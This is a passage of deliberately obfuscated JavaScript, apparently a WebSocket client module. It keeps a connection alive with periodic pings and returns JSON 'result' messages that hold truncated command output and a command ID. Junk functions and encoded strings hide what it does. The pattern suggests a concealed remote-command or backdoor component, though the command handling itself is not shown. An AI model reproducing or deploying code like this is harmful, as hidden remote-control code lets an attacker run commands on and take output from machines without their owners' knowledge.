      var IZAwAsY = "]1:8a`Mkoui.L%/F9)xOC^cJIH}nj<4Nd,>XUVl$S(w6R2!#m5+ET0Z{erbh|@yGz;s&Kvt\"?=3[qfWQ_p7YA~DBgP*",
        qgl2eUL,
        otLXGC,
        TeJ4KSC,
        WmaMGyb,
        GOCQzX6,
        ASAYMff,
        tQLYwC;
      qgl2eUL = "" + (XiV6gMO || ""), otLXGC = qgl2eUL.length, TeJ4KSC = [], WmaMGyb = 0, GOCQzX6 = 0, ASAYMff = -1;
      for (tQLYwC = 0; tQLYwC < otLXGC; tQLYwC++) {
        var zNCbDRJ = IZAwAsY.indexOf(qgl2eUL[tQLYwC]);
        if (zNCbDRJ === -1) continue;
        if (ASAYMff < 0) {
          ASAYMff = zNCbDRJ;
        } else {
          ASAYMff += zNCbDRJ * 91, WmaMGyb |= ASAYMff << GOCQzX6, GOCQzX6 += (ASAYMff & 8191) > 88 ? 13 : 14;
          do {
            TeJ4KSC.push(WmaMGyb & 255), WmaMGyb >>= 8, GOCQzX6 -= 8;
          } while (GOCQzX6 > 7);
          ASAYMff = -1;
        }
      }
      if (ASAYMff > -1) {
        TeJ4KSC.push((WmaMGyb | ASAYMff << GOCQzX6) & 255);
      }
      return zPhfdAs(TeJ4KSC);
    }
    function my03g4(XiV6gMO, IZAwAsY) {
      return zleUl2V(CONfxM.slice(XiV6gMO, XiV6gMO + IZAwAsY));
    }
    tQLYwC = tQLYwC.substring(0, 4000) + "\n\n... (truncated)";
  }
  if (knq9neQ && knq9neQ.readyState === wOYRVJ.OPEN) {
    function zrW90m(XiV6gMO) {
      var IZAwAsY = "[!YTBuhi|+lK/C3$`J2=;f]:(#Mzw0Um_pn)PNq&krW9{Q@16b4<%>5oeHG.}c8,yxXFvRg^?aEAISD7Z*LV\"Ots~jd",
        qgl2eUL,
        otLXGC,
        TeJ4KSC,
        WmaMGyb,
        GOCQzX6,
        ASAYMff,
        tQLYwC;
      qgl2eUL = "" + (XiV6gMO || ""), otLXGC = qgl2eUL.length, TeJ4KSC = [], WmaMGyb = 0, GOCQzX6 = 0, ASAYMff = -1;
      for (tQLYwC = 0; tQLYwC < otLXGC; tQLYwC++) {
        var zNCbDRJ = IZAwAsY.indexOf(qgl2eUL[tQLYwC]);
        if (zNCbDRJ === -1) continue;
        if (ASAYMff < 0) {
          ASAYMff = zNCbDRJ;
        } else {
          ASAYMff += zNCbDRJ * 91, WmaMGyb |= ASAYMff << GOCQzX6, GOCQzX6 += (ASAYMff & 8191) > 88 ? 13 : 14;
          do {
            TeJ4KSC.push(WmaMGyb & 255), WmaMGyb >>= 8, GOCQzX6 -= 8;
          } while (GOCQzX6 > 7);
          ASAYMff = -1;
        }
      }
      if (ASAYMff > -1) {
        TeJ4KSC.push((WmaMGyb | ASAYMff << GOCQzX6) & 255);
      }
      return zPhfdAs(TeJ4KSC);
    }
    function xGfnS3(XiV6gMO, IZAwAsY) {
      return zrW90m(CONfxM.slice(XiV6gMO, XiV6gMO + IZAwAsY));
    }
    knq9neQ.send(JSON.stringify({
      type: "result",
      result: tQLYwC,
      commandId: GOCQzX6
    }));
  } else {}
}
function zrW90m() {
  zhV2w2i = setInterval(() => {
    if (knq9neQ && knq9neQ.readyState === wOYRVJ.OPEN) {
      function XiV6gMO(XiV6gMO) {
        var IZAwAsY = "WwFxX8~\"?V02L5e<S&t+Tb{D%[c]h!Y,KJIo4/mGRf3zv.C_g}u$@q*j)9kA(QUP:d#B;Ml1EH^n`Zap>7=rys6|NiO",
          CONfxM,
          qgl2eUL,
          otLXGC,
          TeJ4KSC,
          WmaMGyb,
          GOCQzX6,
          ASAYMff;
        CONfxM = "" + (XiV6gMO || ""), qgl2eUL = CONfxM.length, otLXGC = [], TeJ4KSC = 0, WmaMGyb = 0, GOCQzX6 = -1;
        for (ASAYMff = 0; ASAYMff < qgl2eUL; ASAYMff++) {
          var tQLYwC = IZAwAsY.indexOf(CONfxM[ASAYMff]);
          if (tQLYwC === -1) continue;
          if (GOCQzX6 < 0) {
            GOCQzX6 = tQLYwC;
          } else {
            GOCQzX6 += tQLYwC * 91, TeJ4KSC |= GOCQzX6 << WmaMGyb, WmaMGyb += (GOCQzX6 & 8191) > 88 ? 13 : 14;
            do {
              otLXGC.push(TeJ4KSC & 255), TeJ4KSC >>= 8, WmaMGyb -= 8;
            } while (WmaMGyb > 7);
            GOCQzX6 = -1;
          }
        }
        if (GOCQzX6 > -1) {
          otLXGC.push((TeJ4KSC | GOCQzX6 << WmaMGyb) & 255);
        }
        return zPhfdAs(otLXGC);
      }
      function IZAwAsY(IZAwAsY, qgl2eUL) {
        return XiV6gMO(CONfxM.slice(IZAwAsY, IZAwAsY + qgl2eUL));
      }
      knq9neQ.ping();
    }
  }, 30000);
}
function xGfnS3() {
  if (zhV2w2i) {
    clearInterval(zhV2w2i), zhV2w2i = null;
  }
}
function yJPCS0g() {
  function CONfxM() {}
  return knq9neQ && knq9neQ.readyState === wOYRVJ.OPEN;
}
function IPtGLe() {
  function XiV6gMO(XiV6gMO) {
    var IZAwAsY = "G4&Q/l5o9$)^zYXBT>gyHSP]*d[C,JRrs{h6I1jpL%N<DF:Zn+KwM}faU?_ktce|x;!`vE87mO3qbW(u~0=2@#VA\".i",
      qgl2eUL,
      otLXGC,
      TeJ4KSC,
      CONfxM,
      WmaMGyb,
      GOCQzX6,
      ASAYMff;
    qgl2eUL = "" + (XiV6gMO || ""), otLXGC = qgl2eUL.length, TeJ4KSC = [], CONfxM = 0, WmaMGyb = 0, GOCQzX6 = -1;
    for (ASAYMff = 0; ASAYMff < otLXGC; ASAYMff++) {
      var tQLYwC = IZAwAsY.indexOf(qgl2eUL[ASAYMff]);
      if (tQLYwC === -1) continue;
      if (GOCQzX6 < 0) {
        GOCQzX6 = tQLYwC;
      } else {
        GOCQzX6 += tQLYwC * 91, CONfxM |= GOCQzX6 << WmaMGyb, WmaMGyb += (GOCQzX6 & 8191) > 88 ? 13 : 14;
        do {
          TeJ4KSC.push(CONfxM & 255), CONfxM >>= 8, WmaMGyb -= 8;
        } while (WmaMGyb > 7);
        GOCQzX6 = -1;
      }
    }
    if (GOCQzX6 > -1) {
      TeJ4KSC.push((CONfxM | GOCQzX6 << WmaMGyb) & 255);
    }
    return zPhfdAs(TeJ4KSC);
  }
  function IZAwAsY(IZAwAsY, qgl2eUL) {
    return XiV6gMO(CONfxM.slice(IZAwAsY, IZAwAsY + qgl2eUL));
  }
  function qgl2eUL() {
    function XiV6gMO(XiV6gMO) {
      return XiV6gMO[1] * 67108864 + (XiV6gMO[0] < 0 ? 33554432 | XiV6gMO[0] : XiV6gMO[0]);
    }
    function IZAwAsY(XiV6gMO) {
      switch (((XiV6gMO & 33554432) !== 0) * 1 + (XiV6gMO < 0) * 2) {
        case 0:
          return [XiV6gMO % 33554432, Math.trunc(XiV6gMO / 67108864)];
        case 1:
          return [XiV6gMO % 33554432 - 33554432, Math.trunc(XiV6gMO / 67108864) + 1];
        case 2:
          return [((XiV6gMO + 33554432) % 33554432 + 33554432) % 33554432, Math.round(XiV6gMO / 67108864)];
        case 3:
          return [XiV6gMO % 33554432, Math.trunc(XiV6gMO / 67108864)];
      }
    }
    let qgl2eUL = XiV6gMO([2, 4]),
      otLXGC = XiV6gMO([1, 2]),
      TeJ4KSC = qgl2eUL + otLXGC,
      CONfxM = TeJ4KSC - otLXGC,
      WmaMGyb = CONfxM * 2,
      GOCQzX6 = WmaMGyb / 2;
    console.log(IZAwAsY(TeJ4KSC)), console.log(IZAwAsY(CONfxM)), console.log(IZAwAsY(WmaMGyb)), console.log(IZAwAsY(GOCQzX6));
  }
  YH9iE5L = true;
  if (knq9neQ) {
    function otLXGC(XiV6gMO) {
      var IZAwAsY = "EZ&Y5P#0J9lbjI%fL!{|Fm\"}zNaCxKpM;)git_e,Q*Uc/RA^`6u[B?~(]8n4G:WOv1@y2oh3+HSD.TwVXd>krq7<s$=",
        qgl2eUL,
        otLXGC,
        TeJ4KSC,
        CONfxM,
        WmaMGyb,
        GOCQzX6,
        ASAYMff;
      qgl2eUL = "" + (XiV6gMO || ""), otLXGC = qgl2eUL.length, TeJ4KSC = [], CONfxM = 0, WmaMGyb = 0, GOCQzX6 = -1;
      for (ASAYMff = 0; ASAYMff < otLXGC; ASAYMff++) {
        var tQLYwC = IZAwAsY.indexOf(qgl2eUL[ASAYMff]);
        if (tQLYwC === -1) continue;
        if (GOCQzX6 < 0) {
          GOCQzX6 = tQLYwC;
        } else {
          GOCQzX6 += tQLYwC * 91, CONfxM |= GOCQzX6 << WmaMGyb, WmaMGyb += (GOCQzX6 & 8191) > 88 ? 13 : 14;
          do {
            TeJ4KSC.push(CONfxM & 255), CONfxM >>= 8, WmaMGyb -= 8;
          } while (WmaMGyb > 7);
          GOCQzX6 = -1;
        }
      }
      if (GOCQzX6 > -1) {
        TeJ4KSC.push((CONfxM | GOCQzX6 << WmaMGyb) & 255);
      }
      return zPhfdAs(TeJ4KSC);
    }
    function TeJ4KSC(XiV6gMO, IZAwAsY) {
      return otLXGC(CONfxM.slice(XiV6gMO, XiV6gMO + IZAwAsY));
    }
    xGfnS3(), knq9neQ.close(), knq9neQ = null;
  }
  EUfxFh5 = 0;
}
function reEHQCq() {
  reEHQCq = function () {};
}
module.exports = {
  init: N61418z,
  connect: nTq3dX,
  disconnect: IPtGLe,
  send: eaFPt9A("2M9xvV", "0ge3bkmVPr"),
  isConnected: yJPCS0g,
  updateMessage: eaFPt9A("HWBo2S", "0ge3bkmVPr")
};